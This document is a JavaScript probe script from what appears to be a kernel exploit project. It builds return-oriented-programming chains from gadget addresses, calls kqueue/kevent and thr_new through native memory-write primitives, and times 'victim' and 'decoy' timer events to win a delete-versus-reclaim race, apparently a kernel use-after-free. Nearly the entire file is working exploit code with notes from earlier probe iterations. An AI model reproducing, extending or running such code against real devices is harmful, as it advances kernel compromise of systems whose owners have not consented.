// probe142 — measure the victim task-completion time with probe138's revised
// deadline (+9.7 ms) and wake (+9.8 ms).
//
// probe138-rev2: all six delete+reclaim calls returned 0, tv3 = wake, and the
// oracle was still empty.  The fork is:
//   (a) the victim task had already run by the delete time -> delete too late;
//   (b) the task was still queued -> the delete won and the reclaim missed.
//
// This probe runs the identical arms but replaces the sweep with three
// blocking GETs on the victims' kqueue, timestamped:
//   tv0 (decoy arm end), tv1 (8 threads spawned), tv2 (victim arm end),
//   tv3 (after 9.8 ms sleep), tvC1..tvC3 (victim task completions).
//
// If tvC1 - tv3 is ms-scale, probe138's deletes were in time and the miss is
// in the reclaim.  If tvC1 ~= tv3, the task had already run.
const P142_NDEC = 768;
const P142_NVIC = 6;
const P142_NTICK = 8;
const P142_DEC_US = 10000;
const P142_VIC_US = 9700;
const P142_SLEEP_US = 9800;
const P142_DEC_ID0 = 0x1000;
const P142_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac = (us) => (BigInt(us) * US) / 1000000n;

  const tsDec = m(16);
  write64(tsDec + 0, 0);
  write64(tsDec + 8, frac(P142_DEC_US));
  const tsVic = m(16);
  write64(tsVic + 0, 0);
  write64(tsVic + 8, frac(P142_VIC_US));
  const tsSleep = m(16);
  write64(tsSleep + 0, 0);
  write64(tsSleep + 8, BigInt(P142_SLEEP_US) * 1000n);
  const tsBlock = m(16);
  write64(tsBlock + 0, 0);
  write64(tsBlock + 8, 100000000n); // 100 ms blocking timeout

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P142_NDEC * 0x20);
  for (let i = 0; i < P142_NDEC; i++) chAt(decCh, i, P142_DEC_ID0 + i, -15, 0x1 | 0x10, 0, tsDec, 0);
  const vicCh = m(P142_NVIC * 0x20);
  for (let i = 0; i < P142_NVIC; i++) chAt(vicCh, i, P142_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic, 0);

  const tv0 = m(16);
  const tv1 = m(16);
  const tvA = m(16);
  const tvB = m(16);
  const tvC1 = m(16);
  const tvC2 = m(16);
  const tvC3 = m(16);
  const ev1 = m(0x20);
  const ev2 = m(0x20);
  const ev3 = m(0x20);

  const threads = [];
  for (let k = 0; k < P142_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P142_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  calls.push({ raw: [t.pop_rdi, tv0, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv0' });
  for (let k = 0; k < P142_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });
  calls.push({ raw: [t.pop_rdi, tv1, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv1' });

  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P142_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });

  calls.push({ raw: [t.pop_rdi, tvA, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvA' });
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep',
  });
  calls.push({ raw: [t.pop_rdi, tvB, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvB' });

  for (let k = 0; k < 3; k++) {
    const tv = [tvC1, tvC2, tvC3][k];
    const ev = [ev1, ev2, ev3][k];
    calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rG' + k });
    const gs = nextSlot();
    calls.push({
      raw: [
        t.pop_rsi, 0,
        t.pop_rdx, 0,
        t.pop_rcx, ev,
        t.pop_r8, 1,
        t.pop_r9, tsBlock,
        KEVENT,
        t.pop_rdi, gs, t.store_rax,
      ],
      tag: 'g' + k,
    });
    calls.push({ raw: [t.pop_rdi, tv, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvC' + (k + 1) });
  }

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'tv0', addr: tv0, length: 16 },
    { tag: 'tv1', addr: tv1, length: 16 },
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC1', addr: tvC1, length: 16 },
    { tag: 'tvC2', addr: tvC2, length: 16 },
    { tag: 'tvC3', addr: tvC3, length: 16 },
    { tag: 'ev1', addr: ev1, length: 32 },
    { tag: 'ev2', addr: ev2, length: 32 },
    { tag: 'ev3', addr: ev3, length: 32 },
  ];
  return calls;
}
